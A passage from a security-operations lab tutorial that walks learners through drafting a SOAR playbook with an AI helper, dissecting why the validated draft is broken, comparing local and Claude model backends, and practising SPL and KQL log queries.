**The idea.** The helper can draft a SOAR playbook in the lab's YAML format. It checks the draft with the
same `_validate_playbook` you used in lesson 12 and saves it to `soar\playbooks\drafts\`, a folder the SOAR
**never loads** (and git ignores). "Valid" there means: the YAML parses, the actions exist, the expressions
compile. It does **not** mean the playbook works.

**What we're going to do.** Draft the Domain Admins playbook you wrote by hand in lesson 12, then test it
with the dry run from lesson 12.

**Do it.** In PowerShell, in `$HOME\soc-lab`:

```powershell
.\lab ai playbook "When a new member is added to Domain Admins: enrich the users, query the Security log for who made the change, score it, after approval disable the new account and notify."
```

Then dry-run the draft with `dryrun.py` from lesson 12, step 7 (if you deleted it, create it again from
there):

```powershell
.\.venv\Scripts\python dryrun.py soar\playbooks\drafts\domain-admin-addition.yml domain-admin
```

**What you should see.** The draft (your draft may differ a little):

```yaml
name: domain-admin-addition
title: New member added to Domain Admins group
trigger:
  title_any: ["New member added to Domain Admins"]
priority: 70
group_by: user
steps:
  - id: enrich_user
    action: enrich_identity
  - id: query_security_log
    action: query_splunk
    with:
      name: who made the change
      spl: >
        index=windows sourcetype=win_event ID=4720 "New member added to Domain Admins"
        | search "TargetUserName={{ alert.user }}"
        | stats count earliest(_time) AS first_change by TargetUserName
  - id: score
    action: score
    with:
      add:
        "new admin addition": "{{ 50 if steps.query_security_log.count else 0 }}"
  - id: approve
    action: require_approval
    when: "steps.score.total >= 50"
    with: {message: "Disable account {{ alert.user }} and investigate the change?"}
  - id: disable_account
    action: disable_user
    when: "steps.approve.approved"
    with: {user: "{{ alert.user }}"}
  - id: notify
    action: notify
    with: {message: "Domain Admin account {{ alert.user }} disabled and case {{ case.id }} created."}

Valid draft saved to $HOME\soc-lab\soar\playbooks\drafts\domain-admin-addition.yml - review it, then move it to soar/playbooks/ to activate.
```

The dry run:

```text
  New case from splunk alert 'Member Added to a Privileged Domain or Local Group' (high)
  Running playbook 'triage-only'
  Extracted IOCs: {'host': 1, 'user': 2, 'ip': 0, 'domain': 0, 'sha256': 0}
  Threat intel: 0 hit(s)
  Playbook finished
```

**What just happened.** "Valid", and yet broken in almost every step:

| Problem | Why it matters |
|---|---|
| `title_any: ["New member added to Domain Admins"]` | No lab alert has that title (it is "Member Added to a Privileged Domain or Local Group"), so the playbook never runs: the dry run fell back to `triage-only`. |
| `index=windows sourcetype=win_event ID=4720` | That index and sourcetype don't exist (it's `index=wineventlog`), and 4720 is "user created", not "added to group" (4728). |
| `alert.user` | Doesn't exist; it is `alert.users` (a list). Every message and the account to disable would be empty. |
| `when: "steps.score.total >= 50"` | The score step returns `score`, not `total`. With the trigger fixed, the dry run **crashes** here: `UndefinedError: 'dict object' has no attribute 'total'`. |
| `group_by: user` | Groups by the first user in the alert, which may be the admin who made the change, not the new member. |

Your review checklist before anything moves from `drafts\` to `soar\playbooks\`: the trigger matches real
alert titles; `require_approval` comes **before** every disruptive action; the account to disable is the
**new member**, not the actor; every query runs and returns rows (run them yourself); every name it reads
(`alert.users`, `steps.<id>.count`, `ctx.score`) really exists; and a dry run behaves as expected. Compare
with your hand-written `privileged-group-change.yml` from lesson 12.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `.\lab ai playbook "..."` | Drafts a playbook from your description, checks it with `_validate_playbook`, saves it if valid. |
| `soar\playbooks\drafts\` | Draft folder: never loaded by the SOAR, ignored by git. |
| `dryrun.py <file> domain-admin` | Lesson 12's helper: runs one playbook on the sample Domain Admins alert in a temporary SOAR. |
| `Running playbook 'triage-only'` | No playbook's trigger matched, so the SOAR used its built-in fallback (extract IOCs, check TI). |

**How this leads to the next step.** All of this ran on a free local model. Would a stronger, paid model
change the picture, and what would it cost you?

---

### Step 12 - Choose a backend

**The idea.** The helper can use two **backends**. The local one is free and private but small. Claude is
much stronger at KQL, SPL and playbooks, but it costs money per request and your prompt leaves your
machine. In a SOC that last point is a **data governance** question: sample rows contain usernames, IPs,
host names, maybe customer data.

**What we're going to do.** Check which model you are running, and look at the raw model without the
lab's help.

**Do it.** In PowerShell, in `$HOME\soc-lab`:

```powershell
docker exec soclab-ollama ollama list
```

Optional: talk to the raw model, with no lab context, no checks and no repair. Ask it the spray question
from step 1 and compare. Type `/bye` to leave.

```powershell
docker exec -it soclab-ollama ollama run qwen2.5-coder:7b
```

**What you should see.**

```text
NAME                ID              SIZE      MODIFIED
qwen2.5-coder:7b    dae161e27b0e    4.7 GB    11 hours ago
```

Every `.\lab ai` answer also starts with the backend in use: `[query helper: ollama / qwen2.5-coder:7b]`.

**What just happened.** The model is a 4.7 GB file running in the `soclab-ollama` container on your GPU.
The raw chat shows the difference grounding makes: without the table list and sample rows the model
writes generic KQL with guessed table and column names, and nothing checks it.

| | Local (Ollama, default) | Claude (`--backend anthropic`) |
|---|---|---|
| Cost | Free | Paid per token (per piece of text sent and received) |
| Quality | Fine for drafts and learning; needs the check-and-repair loop | Much stronger at queries and playbooks |
| Speed | 10-60 s per answer on a laptop GPU | Usually a few seconds |
| Data | Never leaves the machine | The prompt (schema, sample rows, your question) goes to an external API: needs approval in a real SOC |
| Setup | `.\lab start ai` | Sign in once with `ant auth login` (or set `ANTHROPIC_API_KEY`), then add `--backend anthropic` |

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `docker exec soclab-ollama` | Runs a command inside the running Ollama container. |
| `ollama list` | Lists the models stored in Ollama, with their size. |
| `-it` | Interactive terminal: needed for a chat that waits for your typing. |
| `ollama run qwen2.5-coder:7b` | Opens a raw chat with the model. `/bye` quits. |
| `--backend anthropic` / `--backend ollama` | On any `.\lab ai` command: choose the backend (the default `auto` uses Ollama when it is running). |

**How this leads to the next step.** You now check AI output by hand. Lesson 14 shows how to check
detections, queries and even these lessons **automatically**, on every change, with pytest and GitHub Actions.

---

## What you learned

- `.\lab ai "kql: ..."` / `"spl: ..."` writes and checks one query (you must name the language every time), copies
  it to the clipboard and hides the results unless you add `--show`. You run it and conclude.
- `.\lab ai chat` keeps the last few requests, so follow-ups build on earlier queries; every line starts with
  `kql:` or `spl:`, `new` clears history, `exit` quits. The KQL console has the same helper in its **Ask AI** box.
- The helper grounds the model in the lab: role, briefing (`ai\context.py`), real tables, columns, types and
  two sample rows. Small models only copy what they are shown.
- Generate, validate, repair, **review**. A validated query can still answer the wrong question (the spray
  query missed the success; the TI query joined on IP instead of domain).
- Invented data (`datatable`, `print`, `makeresults`) is rejected in code. Correct answers:
  `union withsource=TableName * | summarize Rows = count() by TableName | order by Rows desc` and
  `| tstats count where index=* by index sourcetype | sort - count`.
- Dangerous commands are blocked in code (`UNSAFE_SPL`, no KQL control commands). An LLM may suggest; code
  decides what runs; humans approve what changes anything.
- An AI playbook draft that "validates" can still never trigger, query a non-existent index and crash.
  Review and dry-run it before it goes near `soar\playbooks\`.

## Practice on your own

**1. Ask the helper, in Splunk's language, how many web requests each client IP made and with which user
agents. Check the answer yourself. Which two IPs stand out, and why?**

<details><summary>Answer</summary>

In PowerShell: `.\lab ai --spl "How many web requests did each client IP make, and with which user agents?"`.
A correct search is:

```spl
index=web
| stats count values(useragent) AS agents by clientip
| sort - count
```
<!-- expect: 198.51.100.200; Nikto; 198.51.100.23; python-requests -->

`198.51.100.200` made 132 requests with a **Nikto** user agent (a vulnerability scanner), and
`198.51.100.23` used `python-requests/2.31.0` (a script, not a browser): that is the webshell traffic from
lesson 15's INC-B. Check that the AI's version groups **by clientip** and does not filter anything out.
</details>

**2. In the chat, switch to SPL and ask a follow-up. What do you type, and what does the prompt show
afterwards?**

<details><summary>Answer</summary>

At the `kql>` prompt type, for example, `spl: failed SSH logins per source IP`. The answer is SPL, and the
prompt changes to `spl>`: the language is sticky, so your next question is answered in SPL too, until you
type `kql: ...`.
</details>

**3. Why is `print decoded = base64_decode_tostring("SQBFAFgA")` accepted by the helper when you ask
"decode this base64 string: SQBFAFgA", but rejected when you ask "how many tables are there"?**

<details><summary>Answer</summary>

`print` creates a row from a typed-in value, so the fabricated-data check fires. But the check is skipped
when your request itself asks for literal values: words like `decode`, `base64`, `calculate`,
`test data` or `print` are on the allow list (`LITERAL_OK` in `ai\assistant.py`). Decoding a string you
pasted is a legitimate use of `print`; answering a question about the lab's data with `print` is not.
</details>

**4. Fix the AI draft from step 11 so the dry run reaches the approval. Which lines do you change?**

<details><summary>Answer</summary>

Copy it first so the original stays as evidence: `Copy-Item soar\playbooks\drafts\domain-admin-addition.yml
soar\playbooks\drafts\domain-admin-fixed.yml`, then `code soar\playbooks\drafts\domain-admin-fixed.yml`.
At minimum: `title_any: ["Member Added to a Privileged"]` so it triggers; the query becomes
`index=wineventlog EventID=4728 TargetUserName="Domain Admins" | table _time Computer SubjectUserName MemberName`;
`when: "ctx.score >= 50"` (or no `when` at all) on the approval; remove the `when` from the disable step;
disable the new member, e.g. `foreach: "alert.users | reject('equalto', 'm.reyes') | list"` with
`with: {user: "{{ item }}"}`; and in both messages replace `{{ alert.user }}` with
`{{ alert.users | reject('equalto', 'm.reyes') | join(', ') }}`. (Naming the actor by hand is a shortcut;
better is to take the new member from a query, as `privileged-group-change.yml` does.) Then:
`.\.venv\Scripts\python dryrun.py soar\playbooks\drafts\domain-admin-fixed.yml domain-admin`. The dry run now
reaches `Waiting for analyst approval #1: Disable account svc_bkp and investigate the change?` and, after the
automatic approval, `[SIMULATED] Disabled svc_bkp`.
</details>

## Clean up

When you are done with this lesson, in PowerShell in `$HOME\soc-lab`:

```powershell
.\lab lesson stop 13
```

This stops the services this lesson started (including the AI model, which gives its GPU memory back),
resets the lesson state (SOAR cases and the simulated block/disable lists) and frees the memory. Your data
is kept, so the next start is quick. `.\lab lesson stop 13 --wipe` also deletes the stored data, so the
next start rebuilds everything from scratch (and downloads the AI model again).

The drafts in `soar\playbooks\drafts\` are ignored by git and never loaded; delete them whenever you like.

## Next lesson

[14 - Detection-as-code: pytest, Git and GitHub Actions](14-detection-as-code-pytest-ci.md)
